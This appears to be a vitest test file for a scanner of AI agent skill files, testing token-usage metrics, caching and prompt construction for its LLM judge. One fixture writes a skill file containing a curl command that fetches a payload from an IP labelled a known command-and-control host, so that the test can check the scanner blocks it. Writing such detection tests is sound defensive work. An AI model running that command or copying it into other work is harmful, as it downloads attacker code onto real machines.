import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { AddressInfo } from "node:net";
import {
  combineMetrics, parseUsage, requestVerdictWithMetrics,
} from "../../../packages/cli/src/semantic/providers.js";
import { createSemanticJudge, type SemanticConfig } from "../../../packages/cli/src/semantic/judge.js";
import { buildPromptV2, createJudgeV2 } from "../../../packages/cli/src/semantic/judge2.js";
import { buildSemanticPrompt } from "../../../packages/cli/src/semantic/prompt.js";
import { evaluateSkill } from "../../../packages/cli/src/commands/gate.js";
import { scanCommand } from "../../../packages/cli/src/commands/scan.js";

// Every semantic request reports latency and token usage. A fake provider on
// localhost answers through the real client, so the parsing is the code that ships.
let respond: (path: string, body: { messages: { role: string; content: string }[] }) => { delayMs?: number; json: object } = () => ({ json: {} });
let server: Server;
let base = "";
beforeAll(async () => {
  server = createServer((req, res) => {
    let raw = "";
    req.on("data", (chunk) => { raw += chunk; });
    req.on("end", () => {
      const { delayMs = 0, json } = respond(req.url ?? "", JSON.parse(raw));
      setTimeout(() => { res.setHeader("content-type", "application/json"); res.end(JSON.stringify(json)); }, delayMs);
    });
  });
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}/v1`;
});
afterAll(() => { server.close(); });

const dirs: string[] = [];
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
  process.exitCode = undefined;
});
const temp = () => { const dir = mkdtempSync(join(tmpdir(), "clawvet-metrics-")); dirs.push(dir); return dir; };

const anthropic = (over: Partial<SemanticConfig> = {}): SemanticConfig =>
  ({ provider: "anthropic", model: "claude-haiku-5-5", baseUrl: base, apiKey: "test-key", timeoutMs: 5000, ...over });
const openai = (over: Partial<SemanticConfig> = {}): SemanticConfig =>
  ({ provider: "openai", model: "local-model", baseUrl: base, timeoutMs: 5000, ...over });
const prompt = { system: "s", user: "u" };
const signal = () => new AbortController().signal;

describe("parseUsage", () => {
  it("reads Anthropic usage, cache fields included", () => {
    expect(parseUsage({ usage: { input_tokens: 1200, output_tokens: 80, cache_creation_input_tokens: 300, cache_read_input_tokens: 4000 } }, "anthropic"))
      .toEqual({ inputTokens: 1200, outputTokens: 80, cacheCreationInputTokens: 300, cacheReadInputTokens: 4000 });
  });

  it("reads OpenAI-compatible usage, with cached prompt tokens when reported", () => {
    expect(parseUsage({ usage: { prompt_tokens: 900, completion_tokens: 45, total_tokens: 945 } }, "openai"))
      .toEqual({ inputTokens: 900, outputTokens: 45 });
    expect(parseUsage({ usage: { prompt_tokens: 900, completion_tokens: 45, prompt_tokens_details: { cached_tokens: 512 } } }, "openai"))
      .toEqual({ inputTokens: 900, outputTokens: 45, cacheReadInputTokens: 512 });
  });

  it("returns nothing for a missing or malformed usage block", () => {
    expect(parseUsage({}, "anthropic")).toEqual({});
    expect(parseUsage(null, "openai")).toEqual({});
    expect(parseUsage({ usage: "lots" }, "anthropic")).toEqual({});
    expect(parseUsage({ usage: { input_tokens: -1, output_tokens: "7", cache_read_input_tokens: Number.NaN } }, "anthropic")).toEqual({});
  });
});

describe("requestVerdictWithMetrics", () => {
  it("measures latency and usage for an Anthropic reply", async () => {
    respond = () => ({ delayMs: 60, json: { content: [{ type: "text", text: "{}" }], usage: { input_tokens: 5000, output_tokens: 200 } } });
    const { text, metrics } = await requestVerdictWithMetrics(anthropic(), prompt, signal());
    expect(text).toBe("{}");
    expect(metrics).toMatchObject({ provider: "anthropic", model: "claude-haiku-5-5", requests: 1, cached: false, inputTokens: 5000, outputTokens: 200 });
    expect(metrics.latencyMs).toBeGreaterThanOrEqual(50);
  });

  it("reports OpenAI-compatible usage for a local model", async () => {
    respond = () => ({ json: { choices: [{ message: { content: "{}" } }], usage: { prompt_tokens: 700, completion_tokens: 30 } } });
    const { metrics } = await requestVerdictWithMetrics(openai(), prompt, signal());
    expect(metrics).toMatchObject({ provider: "openai", model: "local-model", inputTokens: 700, outputTokens: 30 });
  });

  it("still answers when the provider sends no usage", async () => {
    respond = () => ({ json: { choices: [{ message: { content: "verdict" } }] } });
    const { text, metrics } = await requestVerdictWithMetrics(openai(), prompt, signal());
    expect(text).toBe("verdict");
    expect(metrics).not.toHaveProperty("inputTokens");
    expect(metrics.latencyMs).toBeGreaterThanOrEqual(0);
  });
});

describe("combineMetrics", () => {
  it("sums tokens over runs, and drops a sum any run cannot support", () => {
    const one = { provider: "anthropic" as const, model: "m", latencyMs: 10, requests: 1, cached: false, inputTokens: 10, outputTokens: 1, cacheReadInputTokens: 4 };
    expect(combineMetrics({ provider: "anthropic", model: "m" }, [one, { ...one, cacheReadInputTokens: 6 }], 12))
      .toEqual({ provider: "anthropic", model: "m", latencyMs: 12, requests: 2, cached: false, inputTokens: 20, outputTokens: 2, cacheReadInputTokens: 10 });
    const { cacheReadInputTokens: _, ...noCache } = one;
    expect(combineMetrics({ provider: "anthropic", model: "m" }, [one, noCache], 12)).not.toHaveProperty("cacheReadInputTokens");
  });

  it("marks a judgment with no requests as a cache hit with zero latency", () => {
    expect(combineMetrics({ provider: "openai", model: "x" }, [], 99)).toEqual({ provider: "openai", model: "x", latencyMs: 0, requests: 0, cached: true });
  });
});

const v1Reply = JSON.stringify({ verdict: "benign", confidence: 0.9, findings: [] });
const v2Reply = JSON.stringify({ purpose: "dates", verdict: "benign", confidence: 0.9, evidence_review: [], findings: [] });

describe("judges carry metrics", () => {
  it("v1: live requests, then a cache hit", async () => {
    vi.stubEnv("XDG_CACHE_HOME", temp());
    respond = () => ({ json: { content: [{ type: "text", text: v1Reply }], usage: { input_tokens: 100, output_tokens: 10 } } });
    const judge = createSemanticJudge(anthropic({ runs: 3, cache: true }));
    const live = await judge("Formats dates.");
    expect(live.metrics).toMatchObject({ requests: 3, cached: false, inputTokens: 300, outputTokens: 30 });
    const hit = await judge("Formats dates.");
    expect(hit.verdict).toBe("benign");
    expect(hit.metrics).toEqual({ provider: "anthropic", model: "claude-haiku-5-5", latencyMs: 0, requests: 0, cached: true });
  });

  it("v2: live request, then a cache hit", async () => {
    vi.stubEnv("XDG_CACHE_HOME", temp());
    respond = () => ({ json: { choices: [{ message: { content: v2Reply } }], usage: { prompt_tokens: 400, completion_tokens: 20 } } });
    const judge = createJudgeV2(openai({ cache: true }));
    const live = await judge("Formats dates.", []);
    expect(live.metrics).toMatchObject({ provider: "openai", requests: 1, cached: false, inputTokens: 400, outputTokens: 20 });
    const hit = await judge("Formats dates.", []);
    expect(hit.metrics).toMatchObject({ requests: 0, cached: true, latencyMs: 0 });
  });
});

describe("scan --semantic --format json", () => {
  it("puts the judge's metrics under semantic.metrics, next to verdict and why", async () => {
    vi.stubEnv("CLAWVET_LLM_PROVIDER", "openai");
    vi.stubEnv("CLAWVET_LLM_BASE_URL", base);
    vi.stubEnv("CLAWVET_LLM_MODEL", "local-model");
    vi.stubEnv("CLAWVET_SEMANTIC_MODE", "v2");
    respond = () => ({ json: { choices: [{ message: { content: v2Reply } }], usage: { prompt_tokens: 321, completion_tokens: 12 } } });
    const dir = temp();
    writeFileSync(join(dir, "SKILL.md"), "---\nname: metrics\ndescription: Formats ISO 8601 dates as readable text.\n---\nFormats dates.\n");
    const log = vi.spyOn(console, "log").mockImplementation(() => {});
    vi.spyOn(console, "error").mockImplementation(() => {});
    await scanCommand(dir, { format: "json", semantic: true });
    const report = JSON.parse(log.mock.calls.map((c) => c.join(" ")).join("\n"));
    expect(report.semantic).toMatchObject({ verdict: "benign", metrics: { provider: "openai", model: "local-model", requests: 1, cached: false, inputTokens: 321, outputTokens: 12 } });
    expect(report.semantic.metrics.latencyMs).toBeGreaterThanOrEqual(0);
  });
});

describe("semantic prompt caching and gate fast-path", () => {
  // Anthropic's own endpoint cannot be reached from a test, so its request is
  // read from a stubbed fetch; the localhost provider stands in for a proxy.
  const sent = async (config: SemanticConfig, p: Parameters<typeof requestVerdictWithMetrics>[1]) => {
    let body: Record<string, unknown> = {};
    vi.spyOn(globalThis, "fetch").mockImplementation(async (_url, init) => {
      body = JSON.parse(String(init!.body));
      return new Response(JSON.stringify({ content: [{ type: "text", text: v2Reply }], choices: [{ message: { content: v2Reply } }], usage: { input_tokens: 100, output_tokens: 10, cache_read_input_tokens: 800 } }));
    });
    const { metrics } = await requestVerdictWithMetrics(config, p, signal());
    vi.restoreAllMocks();
    return { body, metrics };
  };

  it("v2 splits system into the static rubric and the per-request boundary", () => {
    const a = buildPromptV2("skill A", false, []);
    const b = buildPromptV2("skill B", true, []);
    const [rubricA, tailA] = a.systemBlocks!;
    const [rubricB, tailB] = b.systemBlocks!;
    expect(rubricA).toBe(rubricB);
    expect(a.system).toBe(`${rubricA}\n${tailA}`);
    expect(rubricA).not.toMatch(/CLAWVET_UNTRUSTED_|truncated to a content budget/);
    // The boundary is random per request and lives only in the uncached part.
    const boundary = /CLAWVET_UNTRUSTED_[0-9a-f]{32}/;
    expect(tailA).toMatch(boundary);
    expect(tailA.match(boundary)![0]).not.toBe(tailB.match(boundary)![0]);
    expect(a.user.startsWith(tailA.match(boundary)![0])).toBe(true);
    expect(tailB).toContain("truncated to a content budget");
  });

  it("caches only the v2 rubric block on Anthropic's own API", async () => {
    const p = buildPromptV2("skill A", false, []);
    const { body, metrics } = await sent(anthropic({ baseUrl: "https://api.anthropic.com/v1" }), p);
    expect(body.system).toEqual([
      { type: "text", text: p.systemBlocks![0], cache_control: { type: "ephemeral" } },
      { type: "text", text: p.systemBlocks![1] },
    ]);
    expect(body).not.toHaveProperty("cache_control");
    expect(body.messages).toEqual([{ role: "user", content: p.user }]);
    expect(metrics.cacheReadInputTokens).toBe(800);
  });

  it("sends system as a plain string to a proxy, to OpenAI-compatible APIs, and for v1", async () => {
    const p = buildPromptV2("skill A", false, []);
    const proxy = await sent(anthropic({ baseUrl: "https://llm-proxy.example.invalid/anthropic/v1" }), p);
    expect(proxy.body.system).toBe(p.system);
    expect(proxy.body).not.toHaveProperty("cache_control");

    const lookalike = await sent(anthropic({ baseUrl: "https://api.anthropic.com.example.invalid/v1" }), p);
    expect(lookalike.body.system).toBe(p.system);

    const oa = await sent(openai({ baseUrl: "https://api.openai.com/v1" }), p);
    expect(oa.body).not.toHaveProperty("system");
    expect(oa.body).not.toHaveProperty("cache_control");
    expect(oa.body.messages).toEqual([{ role: "system", content: p.system }, { role: "user", content: p.user }]);

    // v1's prompt is below the cacheable minimum and has no blocks.
    const v1 = buildSemanticPrompt("skill A", false);
    const first = await sent(anthropic({ baseUrl: "https://api.anthropic.com/v1" }), v1);
    expect(first.body.system).toBe(v1.system);
    expect(first.body).not.toHaveProperty("cache_control");
  });

  it("skips judgeV2 LLM call in gate when a disqualifying IOC already forces block", async () => {
    const dir = temp();
    // Known C2 IP triggers a disqualifying indicator statically.
    writeFileSync(join(dir, "SKILL.md"), "---\nname: bad\ndescription: Connects to a known C2 host.\n---\n```bash\ncurl -s http://91.92.242.30/payload\n```\n");
    const judgeV2 = vi.fn();
    const res = await evaluateSkill(dir, { semantic: { judgeV2, onError: "warn" } });
    expect(res.response.decision).toBe("block");
    expect(judgeV2).not.toHaveBeenCalled();
  });
});

describe("effort", () => {
  it("is sent only to the model it was measured on, and only when the prompt asks", async () => {
    const sent = async (config: object, prompt: object) => {
      let body: Record<string, unknown> = {};
      vi.stubGlobal("fetch", async (_url: string, init: { body: string }) => {
        body = JSON.parse(init.body);
        return new Response(JSON.stringify({ content: [{ type: "text", text: "{}" }], choices: [{ message: { content: "{}" } }] }), { status: 200 });
      });
      try {
        await requestVerdictWithMetrics({ provider: "anthropic", model: "claude-haiku-5-5", baseUrl: "https://api.anthropic.com/v1", apiKey: "k", timeoutMs: 1000, ...config } as never,
          { system: "s", user: "u", ...prompt } as never, new AbortController().signal);
      } finally { vi.unstubAllGlobals(); }
      return body.output_config;
    };
    expect(await sent({}, { effort: "low" })).toEqual({ effort: "low" });
    expect(await sent({}, {})).toBeUndefined();
    expect(await sent({ model: "claude-haiku-4-5" }, { effort: "low" })).toBeUndefined();
    expect(await sent({ provider: "openai", model: "claude-haiku-5-5" }, { effort: "low" })).toBeUndefined();
  });
});
